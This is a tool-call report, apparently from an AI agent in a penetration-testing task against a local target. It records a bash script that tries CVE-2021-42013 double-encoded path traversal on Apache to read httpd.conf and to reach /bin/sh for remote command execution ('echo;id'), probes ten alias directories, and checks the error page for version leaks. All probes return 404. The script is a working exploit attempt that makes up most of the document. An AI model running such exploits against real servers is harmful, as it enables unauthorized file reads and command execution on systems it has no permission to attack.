# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-9
- **Identifier**: apache_config_and_alias_probe
- **Call ID**: 3ETb4quJBJFVgAMMYLhlMSyKsuP

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |-
    #!/bin/bash
    TARGET="http://127.0.0.1:32835"

    echo "=== 1. Attempt to read Apache config via path traversal (if any alias leaks) ==="
    # Try reading httpd.conf through known default paths via CVE-2021-42013 encoding
    # Using .%252e which returned 404 (not 400) - might traverse but file not found
    for conf_path in "/usr/local/apache2/conf/httpd.conf" "/etc/apache2/apache2.conf" "/etc/httpd/conf/httpd.conf" "/usr/local/etc/apache24/httpd.conf"; do
        encoded=$(echo "$conf_path" | sed 's|/|/.%252e/.%252e/.%252e/.%252e/.%252e/.%252e/.%252e/.%252e|')
        STATUS=$(curl -s -o /dev/null -w "%{http_code}" --path-as-is "$TARGET/cgi-bin$encoded")
        echo "Config: $conf_path -> HTTP $STATUS"
    done

    echo ""
    echo "=== 2. Probe non-standard Alias directories with CVE-2021-42013 payload ==="
    # Test common custom alias names that might map to CGI-enabled directories
    for alias_dir in "/app" "/cgi" "/scripts" "/bin" "/exec" "/run" "/cmd" "/api" "/ws" "/gateway"; do
        # Test if directory exists (non-404 response)
        STATUS=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET$alias_dir/")
        if [ "$STATUS" != "404" ]; then
            echo "[FOUND] $alias_dir/ -> HTTP $STATUS"
            # Try CVE-2021-42013 double-encoded traversal for RCE
            RCE_STATUS=$(curl -s -o /tmp/rce_body.txt -w "%{http_code}" --path-as-is "$TARGET$alias_dir/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh?echo;id")
            RCE_SIZE=$(wc -c < /tmp/rce_body.txt)
            echo "  RCE attempt: HTTP $RCE_STATUS ($RCE_SIZE bytes)"
            if [ "$RCE_STATUS" = "200" ]; then
                echo "  [!!!] POTENTIAL RCE RESPONSE:"
                cat /tmp/rce_body.txt
            fi
        else
            echo "[404] $alias_dir/"
        fi
    done

    echo ""
    echo "=== 3. Check error page for ServerSignature/ServerTokens info leak ==="
    curl -s "$TARGET/nonexistent_path_for_error_page_12345" 2>/dev/null | grep -iE "(server|version|admin|contact|path|documentroot)" | head -10

    echo ""
    echo "=== DONE ==="
shell: ""
timeout: 20
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 20 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_473359316.sh
[info] Stdout(stream):
=== 1. Attempt to read Apache config via path traversal (if any alias leaks) ===
Config: /usr/local/apache2/conf/httpd.conf -> HTTP 404
Config: /etc/apache2/apache2.conf -> HTTP 404
Config: /etc/httpd/conf/httpd.conf -> HTTP 404
Config: /usr/local/etc/apache24/httpd.conf -> HTTP 404

=== 2. Probe non-standard Alias directories with CVE-2021-42013 payload ===
[404] /app/
[404] /cgi/
[404] /scripts/
[404] /bin/
[404] /exec/
[404] /run/
[404] /cmd/
[404] /api/
[404] /ws/
[404] /gateway/

=== 3. Check error page for ServerSignature/ServerTokens info leak ===
<p>The requested URL was not found on this server.</p>

=== DONE ===

[info] Execution completed in 0s
``````````

## STDERR

(empty)
